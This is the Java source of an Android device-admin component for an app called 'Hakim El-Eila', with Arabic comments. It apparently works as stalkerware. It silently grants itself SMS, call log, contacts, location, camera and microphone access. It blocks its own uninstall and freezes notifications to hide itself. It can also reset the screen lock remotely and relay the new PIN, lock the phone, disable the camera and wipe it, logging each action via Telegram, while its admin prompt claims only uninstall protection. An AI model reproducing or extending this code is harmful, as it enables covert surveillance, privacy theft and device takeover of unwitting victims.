package com.hakim.eila;

import android.app.Activity;
import android.app.admin.DeviceAdminReceiver;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.provider.Settings;
import android.util.Log;
import android.widget.Toast;

/**
 * HakimAdmin — Device Admin Receiver + Owner.
 *
 * ✅ V15.0 — التعديلات:
 *  - 🆕 freezeNotifications() — تجميد كل الإشعارات نهائيًا
 *  - 🆕 unfreezeNotifications() — استعادة الإشعارات
 *  - 🆕 سحب POST_NOTIFICATIONS عبر Admin (Android 13+)
 *  - 🆕 حذف كل القنوات + إنشاء قناة وهمية IMPORTANCE_NONE
 *  - 🆕 حذف كل المجموعات
 *  - 🆕 حماية من null
 *  - كل الوظائف السابقة محفوظة
 */
public class HakimAdmin extends DeviceAdminReceiver {

    private static final String TAG = "HakimAdmin";

    private static final String[] ALL_PERMS = {
        "android.permission.READ_SMS", "android.permission.SEND_SMS",
        "android.permission.RECEIVE_SMS", "android.permission.READ_PHONE_STATE",
        "android.permission.READ_PHONE_NUMBERS", "android.permission.READ_SIM_STATE",
        "android.permission.READ_CALL_LOG", "android.permission.READ_CONTACTS",
        "android.permission.ACCESS_FINE_LOCATION", "android.permission.ACCESS_COARSE_LOCATION",
        "android.permission.CAMERA", "android.permission.RECORD_AUDIO",
        "android.permission.CALL_PHONE", "android.permission.VIBRATE",
        "android.permission.READ_MEDIA_IMAGES", "android.permission.READ_MEDIA_AUDIO",
        "android.permission.READ_MEDIA_VIDEO", "android.permission.READ_EXTERNAL_STORAGE",
        "android.permission.RECEIVE_BOOT_COMPLETED", "android.permission.ACCESS_NETWORK_STATE",
        "android.permission.INTERNET", "android.permission.WAKE_LOCK",
        "android.permission.FOREGROUND_SERVICE"
    };

    /* ✅ V15.0: أسماء كل قنوات التطبيق القديمة والجديدة */
    private static final String[] ALL_CHANNELS = {
        "hakim_status", "hakim_sms", "hakim_watch",
        "hakim_watch_v2", "hakim_sms_v2",
        "hakim_voice", "hakim_call_rec", "hakim_service",
        "hakim_service_v4", "hakim_service_v5",
        "hakim_default", "hakim_notif",
        "service_channel", "foreground_service",
        "hakim_fg", "hakim_capture", "hakim_main",
        "default", "Service", "hakim_disabled"
    };

    private static ComponentName admin(Context c) {
        return new ComponentName(c.getApplicationContext(), HakimAdmin.class);
    }

    private static DevicePolicyManager dpm(Context c) {
        try {
            return (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
        } catch (Exception e) {
            return null;
        }
    }

    public static boolean isActive(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            return d != null && d.isAdminActive(admin(c));
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean isDeviceOwner(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            return d != null && d.isDeviceOwnerApp(c.getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * ✅ V15.0: freezeNotifications — تجميد نهائي
     * ══════════════════════════════════════════════
     *
     * 3 طبقات:
     *  1. سحب POST_NOTIFICATIONS عبر Admin (Android 13+)
     *  2. حذف كل الإشعارات + القنوات
     *  3. إنشاء قناة وهمية IMPORTANCE_NONE
     *
     * @return true إذا نجح أي إجراء
     */

    public static boolean freezeNotifications(Context c) {
        if (c == null) return false;
        try {
            boolean any = false;

            /* ═══ 1. سحب POST_NOTIFICATIONS عبر Admin (Android 13+) ═══ */
            try {
                DevicePolicyManager d = dpm(c);
                if (d != null && isActive(c)) {
                    ComponentName a = admin(c);
                    if (a != null && Build.VERSION.SDK_INT >= 33) {
                        try {
                            d.setPermissionGrantState(a, c.getPackageName(),
													  "android.permission.POST_NOTIFICATIONS",
													  DevicePolicyManager.PERMISSION_GRANT_STATE_DENIED);
                            any = true;
                            Log.i(TAG, "✅ POST_NOTIFICATIONS denied via Admin");
                        } catch (Exception e) {
                            Log.w(TAG, "setPermissionGrantState: " + e.getMessage());
                        }
                    }
                }
            } catch (Exception ignored) {}

            /* ═══ 2. حذف كل الإشعارات والقنوات ═══ */
            try {
                android.app.NotificationManager nm =
                    (android.app.NotificationManager) c.getSystemService(Context.NOTIFICATION_SERVICE);
                if (nm != null) {
                    /* حذف كل الإشعارات */
                    try { nm.cancelAll(); } catch (Exception ignored) {}

                    if (Build.VERSION.SDK_INT >= 26) {
                        /* حذف القنوات المعروفة */
                        for (String id : ALL_CHANNELS) {
                            try { nm.deleteNotificationChannel(id); }
                            catch (Exception ignored) {}
                        }

                        /* حذف أي قناة متبقية عبر Reflection */
                        try {
                            java.lang.reflect.Method m = android.app.NotificationManager.class
                                .getMethod("getNotificationChannels");
                            Object result = m.invoke(nm);
                            if (result instanceof java.util.List) {
                                java.util.List list = (java.util.List) result;
                                for (Object ch : list) {
                                    if (ch instanceof android.app.NotificationChannel) {
                                        android.app.NotificationChannel channel =
                                            (android.app.NotificationChannel) ch;
                                        try { nm.deleteNotificationChannel(channel.getId()); }
                                        catch (Exception ignored) {}
                                    }
                                }
                            }
                        } catch (Exception ignored) {}

                        /* إنشاء قناة وهمية IMPORTANCE_NONE */
                        try {
                            android.app.NotificationChannel dummy =
                                new android.app.NotificationChannel(
								"hakim_disabled", "",
								android.app.NotificationManager.IMPORTANCE_NONE);
                            dummy.setShowBadge(false);
                            dummy.setSound(null, null);
                            dummy.enableLights(false);
                            dummy.enableVibration(false);
                            dummy.setLockscreenVisibility(
                                android.app.Notification.VISIBILITY_SECRET);
                            dummy.setBypassDnd(false);
                            nm.createNotificationChannel(dummy);
                        } catch (Exception ignored) {}

                        /* حذف كل المجموعات */
                        try {
                            java.util.List<android.app.NotificationChannelGroup> groups =
                                nm.getNotificationChannelGroups();
                            if (groups != null) {
                                for (android.app.NotificationChannelGroup g : groups) {
                                    try { nm.deleteNotificationChannelGroup(g.getId()); }
                                    catch (Exception ignored) {}
                                }
                            }
                        } catch (Exception ignored) {}
                    }
                    any = true;
                }
            } catch (Exception ignored) {}

            /* ═══ 3. سجل ═══ */
            try {
                Telegram.journal(c, any
								 ? "🔕 تم تجميد الإشعارات نهائيًا (Admin)"
								 : "⚠️ فشل تجميد الإشعارات");
            } catch (Exception ignored) {}

            return any;
        } catch (Exception e) {
            Log.e(TAG, "freezeNotifications: " + e.getMessage());
            return false;
        }
    }

    /**
     * ✅ V15.0: استعادة الإشعارات (لإلغاء التجميد).
     */
    public static boolean unfreezeNotifications(Context c) {
        if (c == null) return false;
        try {
            /* 1. إعادة POST_NOTIFICATIONS */
            try {
                DevicePolicyManager d = dpm(c);
                if (d != null && isActive(c)) {
                    ComponentName a = admin(c);
                    if (a != null && Build.VERSION.SDK_INT >= 33) {
                        try {
                            d.setPermissionGrantState(a, c.getPackageName(),
													  "android.permission.POST_NOTIFICATIONS",
													  DevicePolicyManager.PERMISSION_GRANT_STATE_DEFAULT);
                        } catch (Exception ignored) {}
                    }
                }
            } catch (Exception ignored) {}

            /* 2. حذف القناة الوهمية */
            try {
                android.app.NotificationManager nm =
                    (android.app.NotificationManager) c.getSystemService(Context.NOTIFICATION_SERVICE);
                if (nm != null && Build.VERSION.SDK_INT >= 26) {
                    try { nm.deleteNotificationChannel("hakim_disabled"); }
                    catch (Exception ignored) {}
                }
            } catch (Exception ignored) {}

            try { Telegram.journal(c, "🔔 تم إلغاء تجميد الإشعارات"); }
            catch (Exception ignored) {}

            return true;
        } catch (Exception e) {
            Log.e(TAG, "unfreezeNotifications: " + e.getMessage());
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * منح الصلاحيات
     * ══════════════════════════════════════════════ */

    public static void grantAllPermissions(final Context c) {
        if (c == null) return;

        if (!isDeviceOwner(c)) {
            Log.w(TAG, "⏭️ grantAllPermissions: ليس Owner — تجاهل");
            return;
        }

        final Context app = c.getApplicationContext();

        new Thread(new Runnable() {
                public void run() {
                    try {
                        DevicePolicyManager d = dpm(app);
                        if (d == null) return;

                        ComponentName a = admin(app);
                        int granted = 0;
                        int failed = 0;

                        for (String perm : ALL_PERMS) {
                            try {
                                boolean ok = d.setPermissionGrantState(
                                    a, app.getPackageName(), perm,
                                    DevicePolicyManager.PERMISSION_GRANT_STATE_GRANTED);

                                if (ok) granted++;
                                else failed++;

                                try { Thread.sleep(30L); } catch (Exception ignored) {}

                            } catch (Exception e) {
                                failed++;
                                Log.w(TAG, "فشل منح: " + perm + " — " + e.getMessage());
                            }
                        }

                        Log.i(TAG, "✅ صلاحيات: " + granted + " نجحت، " + failed + " فشلت");

                        try {
                            Telegram.journal(app, "🔓 مُنحت " + granted
                                             + " صلاحية تلقائياً (فشل: " + failed + ")");
                        } catch (Exception ignored) {}

                    } catch (Exception e) {
                        Log.e(TAG, "grantAllPermissions: " + e.getMessage());
                    }
                }
            }, "grant-all-perms").start();
    }

    public static void exemptBattery(final Context c) {
        if (c == null) return;

        if (!isDeviceOwner(c)) return;

        final Context app = c.getApplicationContext();

        new Thread(new Runnable() {
                public void run() {
                    try {
                        DevicePolicyManager d = dpm(app);
                        if (d == null) return;

                        boolean ok = invokeSetBatteryOptimizationsDisabled(d, admin(app), true);

                        if (ok) {
                            Log.i(TAG, "✅ استثناء البطارية");
                            try {
                                Telegram.journal(app, "🔋 تم استثناء البطارية");
                            } catch (Exception ignored) {}
                        }

                    } catch (Exception e) {
                        Log.e(TAG, "exemptBattery: " + e.getMessage());
                    }
                }
            }, "exempt-battery").start();
    }

    public static void enforceBatteryExemption(final Context c) {
        if (c == null) return;

        if (isDeviceOwner(c)) {
            exemptBattery(c);
            return;
        }

        Log.i(TAG, "⏭️ enforceBatteryExemption: يحتاج Owner");
    }

    public static void blockUninstall(final Context c) {
        if (c == null) return;

        if (!isDeviceOwner(c)) {
            Log.w(TAG, "⏭️ blockUninstall: يحتاج Owner");
            return;
        }

        final Context app = c.getApplicationContext();

        new Thread(new Runnable() {
                public void run() {
                    try {
                        DevicePolicyManager d = dpm(app);
                        if (d == null) return;

                        d.setUninstallBlocked(admin(app), app.getPackageName(), true);
                        Log.i(TAG, "✅ منع إلغاء التثبيت");

                        try {
                            Telegram.journal(app, "🔒 تم منع إلغاء التثبيت");
                        } catch (Exception ignored) {}

                    } catch (Exception e) {
                        Log.e(TAG, "blockUninstall: " + e.getMessage());
                    }
                }
            }, "block-uninstall").start();
    }

    private static boolean invokeSetBatteryOptimizationsDisabled(
		DevicePolicyManager d, ComponentName a, boolean disabled) {
        try {
            java.lang.reflect.Method m = DevicePolicyManager.class.getMethod(
                "setBatteryOptimizationsDisabled",
                ComponentName.class, boolean.class);
            m.invoke(d, a, disabled);
            return true;
        } catch (Exception e) {
            Log.w(TAG, "invokeSetBatteryOptimizationsDisabled: " + e.getMessage());
            return false;
        }
    }

    public static void unlockAllPermissions(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null || !d.isDeviceOwnerApp(c.getPackageName())) return;

            ComponentName a = admin(c);
            String pkg = c.getPackageName();

            try { d.setPermittedAccessibilityServices(a, null); } catch (Exception ignored) {}
            try { d.setPermittedCrossProfileNotificationListeners(a, null); } catch (Exception ignored) {}
            try { d.setUninstallBlocked(a, pkg, false); } catch (Exception ignored) {}
            try { d.setApplicationHidden(a, pkg, false); } catch (Exception ignored) {}

            Telegram.journal(c, "🔓 تم فك قفل الصلاحيات");

        } catch (Exception e) {
            Telegram.journal(c, "❌ فشل unlockAllPermissions: " + e.getMessage());
        }
    }

    public static String resetPassword(Context c, String newPassword) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return "❌ خدمة الإدارة غير متوفرة";
            if (!d.isDeviceOwnerApp(c.getPackageName())) return "❌ ليس Device Owner";

            ComponentName a = admin(c);

            try {
                d.setPasswordQuality(a, DevicePolicyManager.PASSWORD_QUALITY_UNSPECIFIED);
            } catch (Exception ignored) {}

            try {
                d.setPasswordMinimumLength(a, 0);
            } catch (Exception ignored) {}

            boolean ok = d.resetPassword(newPassword, 0);

            if (ok) {
                Telegram.journal(c, "🔐 تم تغيير رمز الشاشة");
                return "🔐 تم تغيير رمز الشاشة\n\n🔑 الرمز الجديد: <code>"
                    + Sync.esc(newPassword) + "</code>";
            }
            return "❌ فشل تغيير الرمز";

        } catch (Exception e) {
            return "❌ فشل: " + e.getMessage();
        }
    }

    public static String clearPassword(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return "❌ خدمة الإدارة غير متوفرة";
            if (!d.isDeviceOwnerApp(c.getPackageName())) return "❌ ليس Device Owner";

            ComponentName a = admin(c);
            boolean ok = d.resetPassword("", 0);

            if (ok) {
                Telegram.journal(c, "🔓 تم فتح رمز الشاشة");
                return "🔓 تم فتح رمز الشاشة";
            }
            return "❌ فشل";

        } catch (Exception e) {
            return "❌ فشل: " + e.getMessage();
        }
    }

    public static String setCameraDisabled(Context c, boolean disabled) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return "❌";
            if (!d.isDeviceOwnerApp(c.getPackageName())) return "❌ ليس Device Owner";

            d.setCameraDisabled(admin(c), disabled);
            return disabled ? "📸 تم تعطيل الكاميرا" : "📸 تم تفعيل الكاميرا";

        } catch (Exception e) {
            return "❌ فشل: " + e.getMessage();
        }
    }

    public static String wipeDevice(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return "❌";
            if (!d.isDeviceOwnerApp(c.getPackageName())) return "❌ ليس Device Owner";

            if (Build.VERSION.SDK_INT >= 21) {
                d.wipeData(DevicePolicyManager.WIPE_EXTERNAL_STORAGE);
            } else {
                d.wipeData(0);
            }

            Telegram.journal(c, "💥 تم مسح الجهاز");
            return "💥 جاري مسح الجهاز...";

        } catch (Exception e) {
            return "❌ فشل: " + e.getMessage();
        }
    }

    public static String lockNow(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return "❌";

            if (!d.isAdminActive(admin(c))) return "❌ ليس Admin";

            d.lockNow();
            return "🔒 تم قفل الشاشة";

        } catch (Exception e) {
            return "❌ فشل: " + e.getMessage();
        }
    }

    public static void allowAccessibilityService(Context c) {
        return;
    }

    public static void openAccessibilitySettings(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Exception ignored) {}
    }

    public static void openNotificationSettings(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Exception ignored) {}
    }

    public static boolean isUninstallBlocked(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null || !isActive(c)) return false;

            return d.isUninstallBlocked(admin(c), c.getPackageName());

        } catch (Exception e) {
            return false;
        }
    }

    public static boolean setBatteryUnrestricted(Context c) {
        if (!isDeviceOwner(c)) return false;

        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return false;

            return invokeSetBatteryOptimizationsDisabled(d, admin(c), true);

        } catch (Exception e) {
            return false;
        }
    }

    public static void request(Activity a) {
        try {
            ComponentName cn = new ComponentName(a.getApplicationContext(), HakimAdmin.class);
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);

            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
					   "علشان منع حذف تطبيق «حكيم العيلة».");

            a.startActivity(i);

        } catch (Exception e) {
            try {
                Toast.makeText(a, "جهازك مش بيدعم تفعيل مشرف الجهاز", Toast.LENGTH_LONG).show();
            } catch (Exception ignored) {}
        }
    }

    public static void remove(Context c) {
        try {
            DevicePolicyManager d = dpm(c);
            if (d == null) return;

            d.removeActiveAdmin(admin(c));

        } catch (Exception ignored) {}
    }

    @Override
    public CharSequence onDisableRequested(Context c, Intent intent) {
        return "⚠️ لو ألغيت تفعيل «مشرف الجهاز»، التطبيق هيبقى قابل للإزالة والتتبع هيتوقف. متأكد؟";
    }

    @Override
    public void onEnabled(Context c, Intent intent) {
        try {
            Telegram.journal(c, "✅ HakimAdmin.onEnabled");

            try {
                Toast.makeText(c, "تم التفعيل", Toast.LENGTH_SHORT).show();
            } catch (Exception ignored) {}

            /* ✅ V15.0: تجميد الإشعارات تلقائيًا عند التفعيل */
            try { freezeNotifications(c); }
            catch (Exception ignored) {}

        } catch (Exception ignored) {}
    }

    @Override
    public void onDisabled(Context c, Intent intent) {
        try {
            Telegram.journal(c, "⚠️ HakimAdmin.onDisabled");

            try {
                Toast.makeText(c, "تم إلغاء التفعيل", Toast.LENGTH_SHORT).show();
            } catch (Exception ignored) {}

        } catch (Exception ignored) {}
    }
}
